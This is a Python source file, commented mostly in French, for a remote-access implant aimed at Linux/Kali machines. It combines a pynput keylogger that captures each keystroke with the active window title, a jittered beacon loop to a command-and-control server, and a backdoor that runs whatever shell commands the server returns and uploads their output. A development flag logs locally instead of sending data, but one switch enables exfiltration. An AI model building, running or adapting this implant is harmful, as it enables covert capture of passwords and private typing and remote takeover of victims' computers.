import time
import socket
import platform
import subprocess
import sys
import os
import random
import json
import pathlib
import requests
from pynput import keyboard

# Configuration vers la machine Windows 
C2_URL = "http://127.0.0.1:5000/api/v1"
# Development / test mode: when True the implant will NOT send network requests
# and will instead log actions locally to `implant_dev.log`. Use this for safe
# testing in an isolated environment. Set to False only for legitimate testing
# with a C2 server under your control.
DEV_MODE = True
LOG_PATH = pathlib.Path(__file__).parent.joinpath("implant_dev.log")

# Beacon jitter limits (seconds). Beacon interval will be a random value in
# [BEACON_MIN, BEACON_MAX]. BEACON_MAX must be <= 20s for the requested tests.
BEACON_MIN = 1
BEACON_MAX = 20

def dev_log(entry: dict):
    try:
        LOG_PATH.parent.mkdir(parents=True, exist_ok=True)
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            payload = {"ts": time.time(), **entry}
            f.write(json.dumps(payload, ensure_ascii=False) + "\n")
    except Exception:
        pass

def next_beacon_sleep():
    return random.uniform(BEACON_MIN, BEACON_MAX)

def obtenir_id_unique():
    """Génère une empreinte stable basée sur le nom de la machine Kali."""
    try:
        return subprocess.check_output("hostname", shell=True).decode().strip()
    except:
        return "linux-agent-fallback"

def obtenir_fenetre_active():
    """Récupère dynamiquement le nom de la fenêtre active sous Linux (X11/Kali)."""
    try:
        # Utilise xdotool
        cmd = "xdotool getactivewindow getwindowname"
        nom_fenetre = subprocess.check_output(cmd, shell=True, stderr=subprocess.DEVNULL).decode().strip()
        return nom_fenetre if nom_fenetre else "Terminal/Console"
    except:
        return "Application Linux"

def collecter_fiche_technique():
    """Rassemble les informations de la machine de manière structurée."""
    return {
        "id": f"{socket.gethostname()}_local",
        "hostname": socket.gethostname(),
        "mac": "00:00:00:00:00:00",  
        "os": platform.system(),
        "arch": platform.machine()
    }
# ==========================================
# MODULE KEYLOGGER (TÉLÉMÉTRIE TEMPS RÉEL)
# ==========================================
class KeyloggerStreamer:
    def __init__(self, agent_id):
        self.agent_id = agent_id
        self.derniere_fenetre = ""

    def sur_frappe(self, touche):
        try:
            caractere = touche.char
        except AttributeError:
            caractere = f" [{touche.name}] "

        fenetre_actuelle = obtenir_fenetre_active()
        
        # Structure les données à envoyer au C2
        payload = {
            "agent_id": self.agent_id,
            "touche": caractere,
            "fenetre": fenetre_actuelle
        }
        if DEV_MODE:
            dev_log({"type": "key", "data": payload})
        else:
            try:
                requests.post(f"{C2_URL}/agent/upload/keys", json=payload, timeout=1)
            except:
                pass

    def demarrer(self):
        listener = keyboard.Listener(on_press=self.sur_frappe)
        listener.start()

# ==========================================
# EXÉCUTEUR DE COMMANDES (BACKDOOR)
# ==========================================
def executer_ordre(commande):
    if not commande:
        return ""
    try:
        execution = subprocess.run(commande, shell=True, capture_output=True, text=True, timeout=15)
        return execution.stdout if execution.stdout else execution.stderr
    except Exception as e:
        return f"Erreur d'exécution : {str(e)}"

# ==========================================
# BOUCLE PRINCIPALE
# ==========================================
if __name__ == "__main__":
    print("DEBUUTTTTTTTT")
    info_machine = collecter_fiche_technique()
    print(f"[*] Démarrage de l'agent pour : {info_machine['id']}")
    
    # Lancement du flux de frappes en arrière-plan
    streamer = KeyloggerStreamer(info_machine['id'])
    streamer.demarrer()
    

    while True:
        try:
            url_destination = f"{C2_URL}/agents/beacon"
            if DEV_MODE:
                # In dev mode, do not send network requests for beacons , log locally
                dev_log({"type": "beacon", "data": info_machine})
                print(f"[DEV] Beacon logged locally at {time.strftime('%H:%M:%S')}")
                # Emulate a successful response structure with no command
                class _FakeResp:
                    status_code = 200
                    def json(self_non):
                        return {}
                reponse = _FakeResp()
            else:
                reponse = requests.post(url_destination, json=info_machine, timeout=5)

            if reponse.status_code == 200:
                if not DEV_MODE:
                    print(f"[+] Signal d'existence validé par le serveur à {time.strftime('%H:%M:%S')}")
                ordre = reponse.json().get("commande")
                task_id = reponse.json().get("task_id")
                
                if ordre:
                    resultat = executer_ordre(ordre)
                    payload_resultat = {
                        "agent_id": info_machine['id'],
                        "task_id": task_id,
                        "output": resultat
                    }
                    if DEV_MODE:
                        dev_log({"type": "command_result", "data": payload_resultat})
                    else:
                        try:
                            requests.post(f"{C2_URL}/agents/response", json=payload_resultat, timeout=5)
                        except:
                            pass
            else:
                print(f"[-] Code erreur du serveur : {reponse.status_code}")
                
        except requests.exceptions.RequestException as e:
            print(f"[-] Erreur de connexion au serveur de supervision : {e}") 
        # Sleep with jitter (randomized interval) to simulate variable beacon timing
        time.sleep(next_beacon_sleep())